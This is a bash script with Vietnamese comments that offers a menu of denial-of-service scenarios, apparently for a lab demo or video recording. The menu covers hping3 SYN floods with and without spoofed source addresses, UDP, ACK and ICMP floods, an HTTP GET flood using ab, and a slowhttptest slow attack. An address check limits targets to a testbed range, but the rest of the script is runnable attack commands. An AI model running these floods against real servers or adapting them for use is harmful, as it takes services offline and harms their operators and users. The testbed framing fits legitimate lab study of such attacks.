#!/usr/bin/env bash
# run_attack_demo.sh — Menu chạy các kịch bản tấn công bằng tool thật, CHỈ trong
# testbed cô lập. Dùng cho demo/quay video. (gắn với KICH_BAN_TAN_CONG_NANG_CAO.md)
#
# AN TOÀN: script TỪ CHỐI chạy nếu IP đích không thuộc dải testbed riêng
# (10.0.0.x / 203.0.113.x). Tuyệt đối không nhắm IP/tên miền thật khác.
#
# Dùng:  sudo bash experiments/run_attack_demo.sh 10.0.0.100
set -u
SERVER="${1:-10.0.0.100}"
DUR="${2:-30}"

# --- Chốt an toàn: chỉ cho phép dải testbed cô lập ---
case "$SERVER" in
  10.0.0.*|203.0.113.*) : ;;
  *) echo "[TỪ CHỐI] '$SERVER' không thuộc dải testbed cô lập (10.0.0.x / 203.0.113.x)."
     echo "          Chỉ tấn công server nội bộ của nhóm. Dừng."; exit 1 ;;
esac
need(){ command -v "$1" >/dev/null || { echo "[thiếu] cài: sudo apt install $2"; return 1; }; }

echo "=== DEMO TẤN CÔNG (testbed cô lập) — đích: $SERVER, thời lượng ${DUR}s ==="
echo "  1) SYN flood            (S3)"
echo "  2) SYN flood giả mạo IP (S3S)"
echo "  3) UDP flood            (S4)"
echo "  4) ACK flood            (S7 mở rộng)"
echo "  5) ICMP flood           (S8 mở rộng)"
echo "  6) HTTP GET flood (L7)  (S10 mở rộng)"
echo "  7) Slow attack (L7)     (slowhttptest)"
echo "  0) Thoát"
read -rp "Chọn kịch bản: " CH

countdown(){ for i in 3 2 1; do echo "  bắt đầu sau $i..."; sleep 1; done; }

case "$CH" in
  1) need hping3 hping3 || exit 1; countdown
     sudo timeout "$DUR" hping3 -S -p 80 --flood "$SERVER" ;;
  2) need hping3 hping3 || exit 1; countdown
     sudo timeout "$DUR" hping3 -S -p 80 --flood --rand-source "$SERVER" ;;
  3) need hping3 hping3 || exit 1; countdown
     sudo timeout "$DUR" hping3 --udp -p 80 --flood --rand-source "$SERVER" ;;
  4) need hping3 hping3 || exit 1; countdown
     sudo timeout "$DUR" hping3 -A -p 80 --flood "$SERVER" ;;
  5) need hping3 hping3 || exit 1; countdown
     sudo timeout "$DUR" hping3 --icmp --flood "$SERVER" ;;
  6) need ab apache2-utils || exit 1; countdown
     ab -t "$DUR" -c 500 "http://$SERVER/" ;;
  7) need slowhttptest slowhttptest || exit 1; countdown
     slowhttptest -c 1000 -H -i 10 -r 200 -u "http://$SERVER/" -p 3 -l "$DUR" ;;
  0) echo "Thoát."; exit 0 ;;
  *) echo "Lựa chọn không hợp lệ."; exit 1 ;;
esac
echo "=== Kết thúc. Nhớ Ctrl+C nếu còn tiến trình nền. ==="
